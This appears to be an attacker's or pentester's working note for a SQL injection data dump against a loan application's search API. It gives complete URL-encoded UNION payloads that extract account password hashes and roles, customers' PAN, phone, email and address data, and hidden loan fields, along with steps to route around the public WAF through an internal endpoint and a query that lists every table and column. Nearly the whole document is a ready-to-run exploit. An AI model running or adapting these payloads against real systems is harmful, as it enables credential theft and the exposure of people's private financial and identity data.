# Task 1 — UNION data-dump URLs (actual table DATA, clean HTTP 200)

These return the **rows** of each table as JSON (no SQL-grammar error page). They use `UNION`,
which the **public nginx WAF blocks (403)** — so run them against the **internal / no-WAF endpoint**
(hosts record or `curl --resolve s15.loan.flexicred.world:443:<INTERNAL_APP_IP>`), authenticated as
`sarthi.darji8`. The `zzz'` prefix makes the LIKE match nothing, so the response contains **only** the
dumped table data.

Output columns are the search endpoint's 6 fields:
`id, reference, applicant_name, loan_type, amount_paise, status` — real columns are packed into them
(separator `|` = `0x7c`). `amount_paise` is numeric, so text columns go in the other five slots.

Confirmed schema (`shop_s15`):
- **accounts** (12): id, created_at, email, address, dob, username, **password_hash**, first_name, last_name, bank_name, ifsc, **role**
- **customers** (7): id, full_name, address, phone, email, pan, kyc_status
- **loan_requests** (15): id, reference, applicant_name, loan_type, amount_paise, status, owner_id, purpose, tenure_months, repayment_frequency, repayment_method, repayment_account, interest_rate, submitted_at, updated_at
- **notifications** (4): id, owner_id, message, is_read

---

## accounts — credentials (username, password_hash, role, email, name, bank, ifsc, dob)
decoded: `zzz' UNION SELECT id, username, password_hash, CONCAT(role,0x7c,email), 0, CONCAT(first_name,0x20,last_name,0x7c,bank_name,0x7c,ifsc,0x7c,dob) FROM shop_s15.accounts-- -`
```
https://s15.loan.flexicred.world/api/requests/search?q=zzz%27%20UNION%20SELECT%20id%2C%20username%2C%20password_hash%2C%20CONCAT%28role%2C0x7c%2Cemail%29%2C%200%2C%20CONCAT%28first_name%2C0x20%2Clast_name%2C0x7c%2Cbank_name%2C0x7c%2Cifsc%2C0x7c%2Cdob%29%20FROM%20shop_s15.accounts--%20-
```
→ JSON per row: `reference`=username, `applicant_name`=password_hash, `loan_type`=role|email, `status`=name|bank|ifsc|dob

## customers — PII (full_name, email, phone, pan, kyc, address)
decoded: `zzz' UNION SELECT id, full_name, CONCAT(email,0x7c,phone), pan, 0, CONCAT(kyc_status,0x7c,address) FROM shop_s15.customers-- -`
```
https://s15.loan.flexicred.world/api/requests/search?q=zzz%27%20UNION%20SELECT%20id%2C%20full_name%2C%20CONCAT%28email%2C0x7c%2Cphone%29%2C%20pan%2C%200%2C%20CONCAT%28kyc_status%2C0x7c%2Caddress%29%20FROM%20shop_s15.customers--%20-
```
→ `reference`=full_name, `applicant_name`=email|phone, `loan_type`=pan, `status`=kyc|address

## loan_requests — hidden columns (owner_id, purpose, repayment, submitted_at)
decoded: `zzz' UNION SELECT id, reference, CONCAT(owner_id,0x7c,purpose), CONCAT(repayment_method,0x7c,repayment_account), amount_paise, CONCAT(status,0x7c,submitted_at) FROM shop_s15.loan_requests-- -`
```
https://s15.loan.flexicred.world/api/requests/search?q=zzz%27%20UNION%20SELECT%20id%2C%20reference%2C%20CONCAT%28owner_id%2C0x7c%2Cpurpose%29%2C%20CONCAT%28repayment_method%2C0x7c%2Crepayment_account%29%2C%20amount_paise%2C%20CONCAT%28status%2C0x7c%2Csubmitted_at%29%20FROM%20shop_s15.loan_requests--%20-
```

## notifications — (owner_id, message, is_read)
decoded: `zzz' UNION SELECT id, owner_id, message, is_read, 0, 0 FROM shop_s15.notifications-- -`
```
https://s15.loan.flexicred.world/api/requests/search?q=zzz%27%20UNION%20SELECT%20id%2C%20owner_id%2C%20message%2C%20is_read%2C%200%2C%200%20FROM%20shop_s15.notifications--%20-
```

---

### Notes
- **Public WAF = 403.** These only return 200 from inside (no WAF). Through the proxy, `UNION` is blocked; the clean-200 dump is not possible there — only the error-based 500 leak is.
- If a table's `id` is a non-numeric hash (e.g. `accounts`/`notifications` use hex ids), it maps to the numeric `id` output column as `0`; the real id is still readable by moving it into a text slot, e.g. `… UNION SELECT 0, id, …`.
- To grab **every** table/column from inside: `zzz' UNION SELECT table_name,column_name,3,4,5,6 FROM information_schema.columns WHERE table_schema=database()-- -`
